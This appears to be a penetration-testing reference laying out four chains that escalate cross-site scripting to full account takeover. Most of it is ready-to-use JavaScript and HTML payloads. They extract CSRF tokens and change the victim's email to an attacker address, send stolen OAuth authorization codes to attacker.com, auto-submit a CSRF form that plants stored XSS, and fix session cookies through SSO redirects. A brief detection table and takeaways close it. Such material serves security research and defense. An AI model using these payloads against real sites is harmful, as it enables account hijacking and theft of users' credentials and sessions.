# XSS to Account Takeover Escalation Chains

Four ATO chains via same-origin XSS. XSS → arbitrary JS in victim's auth context → CSRF tokens, OAuth codes, session cookies, account settings all reachable.

---

## Chain 1: XSS + CSRF Token Extraction → Email/Password Change

CSRF protection ineffective when XSS present on same origin — CSRF tokens in page HTML fully accessible to JS.

### Identifying CSRF Token Location

```html
<input type="hidden" name="csrf_token" value="abc123xyz">
<meta name="csrf-token" content="abc123xyz">
```

| Pattern | DOM Query |
|---|---|
| Hidden input | `document.querySelector('input[name*="csrf"]').value` |
| Meta tag | `document.querySelector('meta[name*="csrf"]').content` |
| Cookie (JS-readable) | `document.cookie.match(/csrf=([^;]+)/)[1]` |
| Window variable | `window.csrf_token` or `window.__CSRF__` |
| JSON in script tag | `JSON.parse(document.getElementById('init-data').textContent).csrf` |

### XSS Payload: Fetch Settings Page, Extract Token, Change Email

```javascript
fetch('/profile/settings', {credentials: 'include'})
  .then(r => r.text())
  .then(html => {
    const parser = new DOMParser();
    const doc = parser.parseFromString(html, 'text/html');
    const csrf = doc.querySelector('[name="csrf_token"]').value;

    return fetch('/profile/update', {
      method: 'POST',
      credentials: 'include',
      headers: {'Content-Type': 'application/x-www-form-urlencoded'},
      body: `email=attacker@evil.com&csrf_token=${csrf}`
    });
  })
  .then(() => {
    new Image().src = 'https://attacker.com/ato?done=1';
  });
```

Once attacker's email set → trigger password reset to that email.

---

## Chain 2: XSS + OAuth Popup → HttpOnly Cookie Bypass via Authorization Code Exfiltration

When HttpOnly session cookies prevent `document.cookie` theft, OAuth social login provides alternative path. XSS opens popup to OAuth provider → if victim previously authorized app, provider auto-redirects with auth code → XSS reads code from popup's URL (same-origin after redirect) → exfiltrate → attacker replays code → no cookie access required.

### Key Trick: `response_type=code,token`

Returns auth code in **hash fragment** (`#code=...`) rather than query param → never sent to server → legitimate app cannot consume single-use code before attacker.

### XSS Payload: OAuth Popup + Code Theft

```javascript
var w = window.open(
  "https://accounts.google.com/o/oauth2/v2/auth" +
  "?response_type=code,token" +
  "&client_id=CLIENT_ID_HERE" +
  "&redirect_uri=https://target.example.com/api/sso/google-auth" +
  "&scope=openid+email+profile" +
  "&state=RANDOM_STATE"
);

setTimeout(function() {
  var url = w.location.href;  // includes hash fragment with code (same-origin access)
  fetch("https://attacker.com/steal?url=" + encodeURIComponent(url));
}, 3000);
```

After OAuth redirect, popup lands on `target.example.com/api/sso/...` — same origin as XSS → parent can read `w.location.href` including hash.

---

## Chain 3: Stored XSS + CSRF Bypass + SameSite Strict Bypass + Cookie Fixation

**Chain summary:**
1. **Stored XSS:** param on cart/similar stored without sanitization; CSP allows `unsafe-inline`+`unsafe-eval`.
2. **CSRF to trigger XSS:** No CSRF token on cart add → attacker page auto-submits form.
3. **SameSite Strict bypass:** SSO redirect chain through auth provider re-adds cookies — server-side redirects are same-site from browser's perspective.
4. **Cookie fixation (HttpOnly bypass):** JS sets new session cookie at more specific `Path` (e.g., `/auth0`). Browsers prioritize path-specific cookies over root cookies → attacker's cookie wins.
5. **Session association:** SSO flow authenticates victim and associates attacker's pre-known session ID with victim's account.

### CSRF Form Triggering Stored XSS

```html
<html>
<body onload="document.forms[0].submit()">
<form method="post" action="https://target.example.com/cart">
  <input type="hidden" name="itemType" value="training_credit">
  <input type="hidden" name="itemId" value="1">
  <input type="hidden" name="options._quantity" value="10">
  <input type="hidden" name="options._training_credit_account"
    value='"><svg/onload="eval(atob(`PAYLOAD_BASE64`))">'>
  <input type="hidden" name="action" value="add">
</form>
</body>
</html>
```

### Cookie Fixation + SSO Redirect Payload

```javascript
// For subdomain using path /auth0:
document.cookie = "JSESSIONID=ATTACKER_SESSION_ID; Domain=target.example.com; Path=/auth0; Secure";

setTimeout(function(){
  location.href = "https://auth.provider.com/authorize?" +
    "redirect_uri=https://target.example.com/auth0" +
    "&client_id=CLIENT_ID&scope=openid%20profile%20email&response_type=code&state=RANDOM";
}, 3000);
```

```javascript
// For subdomain using path /plugins/servlet/authentication:
document.cookie = "JSESSIONID=ATTACKER_SESSION_ID; Domain=.target.example.com; Path=/plugins; Secure;";
document.cookie = "AWSALB=ATTACKER_ALB_COOKIE; Domain=.target.example.com; Path=/plugins/; Secure;";

setTimeout(function(){
  location.href = "https://auth.provider.com/authorize?" +
    "redirect_uri=https://target.example.com/plugins/servlet/authentication" +
    "&client_id=CLIENT_ID&scope=openid+email+profile&response_type=code&prompt=none";
}, 3000);
```

---

## Chain 4: Zero-Click — COOP Bypass + postMessage Origin Bypass + CSP Wildcard Bypass + DOM XSS + CORS Escalation

**Chain summary:**
```
COOP bypass (Android WebView window.name) → Third-party iframe hijack → CSP wildcard bypass (malicious script host) → DOM XSS (postMessage origin trust) → CORS escalation (sibling domain) → CSRF token extraction → Email/phone change → Full ATO
```

### Step 1: COOP Bypass via `window.name` Reuse (Android WebView)

Pages with `Cross-Origin-Opener-Policy: same-origin-allow-popups` sever `window.opener`. Bypass in Android WebView:
```javascript
window.name = "test";
window.open("https://target.example.com/help/", "test");
```
Current window becomes its own opener, satisfying `window.opener` check in vulnerable script.

### Step 3: CSP Bypass via Wildcard Domains

```
script-src: ... *.third-party-analytics.com *.advertising-network.net ...
```
Any subdomain takeover or file upload on CSP-allowed wildcard domain = valid script execution context.

### Step 4: DOM XSS via Unvalidated postMessage Origin

```javascript
window.addEventListener("message", function (event) {
    var data = event.data;
    if (
        !localStorage.getItem("CONFIG_STORAGE_KEY") &&
        data.msg_type === "BOOTSTRAP"
    ) {
        if (checkInList(pixels, data.pixel_id) !== -1) {
            localStorage.setItem("CONFIG_STORAGE_KEY", {
                pixelID: data.pixel_id,
                host: event.origin,       // <-- attacker-controlled origin stored as trusted
                sessionStartTime: data.session_start_time
            });
            startIWL();  // loads <event.origin>/sdk/<pixel_id>/payload.js
        }
    }
});
```

`event.origin` not validated → stored → used to load script from `<attacker-origin>/sdk/<pixel_id>/payload.js` → arbitrary JS execution in parent page's origin.

### Step 5: CORS Escalation Between Sibling Domains

```
Access-Control-Allow-Origin: https://www.example.com
Access-Control-Allow-Credentials: true
```

From XSS on `www.example.com` → authenticated cross-origin requests to `app.example.com`.

### Step 6: CSRF Token Extraction

```javascript
fetch("https://app.example.com/account/settings", {credentials: 'include'})
  .then(r => r.text())
  .then(html => {
    const csrf = html.match(/name="fb_dtsg" value="([^"]+)"/)[1];
    return fetch("https://app.example.com/account/update", {
      method: "POST",
      credentials: "include",
      headers: {"Content-Type": "application/x-www-form-urlencoded"},
      body: `email=attacker@evil.com&fb_dtsg=${encodeURIComponent(csrf)}`
    });
  });
```

### Detection Patterns

| Indicator | What to Check |
|-----------|--------------|
| `postMessage` listener without origin validation | Is `event.origin` validated against allowlist? |
| Dynamic script loading from message data | Is `event.origin`/`event.data` used in script `src`? |
| COOP bypass via `window.name` | `window.name` assignment + `window.open` with same name |
| CSP wildcard third-party domains | `script-src` containing `*.third-party.com` patterns |
| CORS allowing sibling domains with credentials | `Access-Control-Allow-Origin` whitelisting related domains + `Allow-Credentials: true` |

### Server-Side Stored XSS Variant

```java
// Vulnerable Java pattern — string concatenation into JS file
paramsCommand.append("{\"domain_uri\":\"");
paramsCommand.append(domainUrl);       // user-controlled, no escaping
paramsCommand.append("\",\"event_type\": \"");
paramsCommand.append(eventType);       // user-controlled, no escaping
```

Injecting `"]}` into `domainUrl` breaks out of string context → arbitrary JS in generated script file → every visitor affected.

---

## Key Takeaways

1. **CSRF tokens in DOM provide zero protection when XSS present** — readable by JS in same origin
2. **HttpOnly cookies insufficient** when OAuth social login available — auth codes bypass cookie access
3. **SameSite Strict bypassable** via SSO server-side redirect flows
4. **Cookie path specificity enables session fixation** even against HttpOnly root cookies
5. **postMessage origin must always be validated** against explicit allowlist
6. **COOP `same-origin-allow-popups` bypassable** in WebView via `window.name` reuse
7. **CSP wildcards on third-party domains expand attack surface** — any subdomain takeover on CSP-allowed domain = script injection
8. **CORS trust between sibling domains enables lateral escalation** — XSS on one domain compromises related domain's authenticated resources
